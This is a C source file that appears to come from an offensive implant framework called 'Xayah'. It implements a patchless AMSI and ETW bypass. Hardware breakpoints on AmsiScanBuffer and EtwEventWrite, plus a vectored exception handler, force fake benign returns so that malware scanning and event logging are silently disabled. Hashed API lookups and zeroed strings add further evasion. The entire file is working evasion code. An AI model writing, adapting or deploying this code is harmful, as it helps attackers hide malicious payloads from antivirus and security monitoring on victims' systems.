/*
 * Bypass.c: Patchless AMSI + ETW bypass (hardware breakpoints + VEH)
 *
 * Places DR0/DR1 HWBPs on AmsiScanBuffer and EtwEventWrite.
 * VEH catches SINGLE_STEP, forces a benign return, resumes.
 * No .text patching → survives integrity checks that catch classic patches.
 */

#include <Xayah.h>
#include <Evasion.h>
#include <Win32.h>
#include <Memory.h>
#include <Hashes.h>
#include <Strings.h>
#include <Debug.h>

#ifndef EXCEPTION_SINGLE_STEP
#define EXCEPTION_SINGLE_STEP 0x80000004L
#endif

#define E_INVALIDARG  0x80070057L

typedef PVOID  (WINAPI *FN_RtlAddVectoredExceptionHandler)(ULONG, PVOID);
typedef BOOL   (WINAPI *FN_GetThreadContext)(HANDLE, PCONTEXT);
typedef BOOL   (WINAPI *FN_SetThreadContext)(HANDLE, PCONTEXT);
typedef HANDLE (WINAPI *FN_GetCurrentThread)(VOID);

/* Advance RIP past the current instruction (approx: leave to ret via RAX) */
static XAYAH VOID ForceReturn( PCONTEXT Ctx, ULONG_PTR RetVal )
{
    Ctx->Rax = RetVal;
    Ctx->Rip = *(DWORD64 *)Ctx->Rsp;
    Ctx->Rsp += 8;
}

XAYAH LONG CALLBACK VehHandler( PEXCEPTION_POINTERS Ep )
{
    NAMESPACE_XAYAH

    if ( Ep->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP )
        return EXCEPTION_CONTINUE_SEARCH;

    DWORD64 rip = Ep->ContextRecord->Rip;

    if ( Instance->Evasion.AmsiScan && rip == (DWORD64)Instance->Evasion.AmsiScan ) {
        ForceReturn( Ep->ContextRecord, (ULONG_PTR)E_INVALIDARG );
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    if ( Instance->Evasion.EtwWrite && rip == (DWORD64)Instance->Evasion.EtwWrite ) {
        ForceReturn( Ep->ContextRecord, 0 );
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    return EXCEPTION_CONTINUE_SEARCH;
}

static XAYAH BOOL SetHwbp( PVOID Addr0, PVOID Addr1 )
{
    NAMESPACE_XAYAH

    FN_GetThreadContext pGet = (FN_GetThreadContext)Instance->Evasion.GetThreadContext;
    FN_SetThreadContext pSet = (FN_SetThreadContext)Instance->Evasion.SetThreadContext;
    FN_GetCurrentThread pCur = (FN_GetCurrentThread)Instance->Evasion.GetCurrentThread;

    if ( !pGet || !pSet || !pCur )
        return FALSE;

    CONTEXT ctx;
    MemSet( &ctx, 0, sizeof(ctx) );
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    HANDLE ht = pCur();
    if ( !pGet( ht, &ctx ) ) return FALSE;

    ctx.Dr0 = (DWORD64)Addr0;
    ctx.Dr1 = Addr1 ? (DWORD64)Addr1 : 0;
    ctx.Dr2 = 0;
    ctx.Dr3 = 0;

    /* Enable DR0 (and DR1 if set): local enable, length 1, execute */
    ctx.Dr7 = 0;
    if ( Addr0 ) ctx.Dr7 |= (1ULL << 0);
    if ( Addr1 ) ctx.Dr7 |= (1ULL << 2);

    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    return pSet( ht, &ctx );
}

XAYAH BOOL BypassInit( VOID )
{
    NAMESPACE_XAYAH

    Instance->Evasion.GetThreadContext =
        LdrFunction( Instance->Modules.Kernel32, HASH_GETTHREADCONTEXT );
    Instance->Evasion.SetThreadContext =
        LdrFunction( Instance->Modules.Kernel32, HASH_SETTHREADCONTEXT );
    Instance->Evasion.GetCurrentThread =
        LdrFunction( Instance->Modules.Kernel32, HASH_GETCURRENTTHREAD );

    FN_RtlAddVectoredExceptionHandler pAddVeh =
        (FN_RtlAddVectoredExceptionHandler)
        LdrFunction( Instance->Modules.Ntdll, HASH_RTLADDVEH );

    if ( !pAddVeh || !Instance->Evasion.GetThreadContext ||
         !Instance->Evasion.SetThreadContext ||
         !Instance->Evasion.GetCurrentThread ) {
        XDBG( "BypassInit: missing APIs" );
        return FALSE;
    }

    /* ---- ETW: EtwEventWrite in ntdll (always present) ---- */
    Instance->Evasion.EtwWrite =
        LdrFunction( Instance->Modules.Ntdll, HASH_ETWEVENTWRITE );

    /* ---- AMSI: load amsi.dll and resolve AmsiScanBuffer ---- */
    {
        PCHAR sDll = XStrDup( XS_AMSI );
        if ( sDll ) {
            PVOID amsi = LdrModuleLoad( sDll );
            RtlSecureZeroMemory( sDll, StringLengthA( sDll ) );
            NtHeapFree( sDll );
            if ( amsi )
                Instance->Evasion.AmsiScan =
                    LdrFunction( amsi, HASH_AMSISCANBUFFER );
        }
    }

    if ( !Instance->Evasion.EtwWrite && !Instance->Evasion.AmsiScan ) {
        XDBG( "BypassInit: no targets" );
        return FALSE;
    }

    Instance->Evasion.VehHandle = pAddVeh( 1, SYMBOL( VehHandler ) );
    if ( !Instance->Evasion.VehHandle ) {
        XDBG( "BypassInit: AddVEH failed" );
        return FALSE;
    }

    /* Prefer AMSI-only HWBP during init: EtwEventWrite is hit constantly
     * (including by our own loader/CRT paths) and nests badly under VEH.
     * ETW is still resolved for a future patchless path; enable DR1 later. */
    if ( Instance->Evasion.AmsiScan ) {
        if ( !SetHwbp( Instance->Evasion.AmsiScan, NULL ) ) {
            XDBG( "BypassInit: HWBP AMSI failed" );
            return FALSE;
        }
    } else if ( Instance->Evasion.EtwWrite ) {
        if ( !SetHwbp( Instance->Evasion.EtwWrite, NULL ) ) {
            XDBG( "BypassInit: HWBP ETW failed" );
            return FALSE;
        }
    }

    XDBG( "BypassInit OK" );
    return TRUE;
}
